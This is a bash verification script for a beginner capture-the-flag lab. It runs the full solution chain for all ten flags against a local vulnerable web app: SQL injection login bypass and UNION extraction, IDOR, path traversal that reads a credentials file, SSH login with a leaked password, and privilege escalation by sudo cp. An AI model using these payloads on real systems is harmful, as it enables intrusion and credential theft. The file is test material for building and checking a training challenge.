#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step.
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2211
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
DEPLOY_PASSWORD="Relaunch2019!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'palimpsest-beginner-relaunch:$n'.encode(), hashlib.sha256).hexdigest()
print(f'HLC{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Flag 1: undocumented info-disclosure refresher (staging checklist) =="
F1=$(SSH "curl -s http://localhost:5000/staging/release-checklist.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 1 "$F1"

echo "== Flag 2: undocumented IDOR refresher (/api/reviews/102) =="
F2=$(SSH "curl -s http://localhost:5000/api/reviews/102" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 2 "$F2"

echo "== Flag 3: SQL injection auth bypass on /login =="
F3=$(SSH "curl -s -X POST http://localhost:5000/login --data \"username=' OR '1'='1' -- &password=x\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 3 "$F3"

echo "== Flag 4: SQL injection UNION extraction on /search =="
F4=$(SSH "curl -s \"http://localhost:5000/search?q=xyz%27%20UNION%20SELECT%20id%2C%20username%2C%20notes%20FROM%20users%20--\"" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 4 "$F4"

echo "== Flag 5: path traversal (easy target) =="
F5=$(SSH "curl -s 'http://localhost:5000/invoice?file=../data/staging_notes.txt'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 5 "$F5"

echo "== Flag 6: path traversal (credential theft) =="
F6=$(SSH "curl -s 'http://localhost:5000/invoice?file=../../opt/deploy_credentials.txt'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 6 "$F6"

echo "== Flag 7-8: SSH foothold with the leaked 'deploy' credential =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
F7=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null deploy@localhost cat user.txt")
check 7 "$F7"
F8=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null deploy@localhost cat notes.txt" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 8 "$F8"

echo "== Flag 9: root-only log, read via the 'cp' GTFOBins escape (cp -> /dev/stdout) =="
F9=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null deploy@localhost 'sudo cp /var/log/palimpsest_ops.log /dev/stdout'" | grep -oE 'HLC\{[a-f0-9]{10}\}')
check 9 "$F9"

echo "== Flag 10: root.txt via the same escape =="
F10=$(SSH "sshpass -p '$DEPLOY_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null deploy@localhost 'sudo cp /root/root.txt /dev/stdout'")
check 10 "$F10"

echo
echo "All 10 flags verified end-to-end."
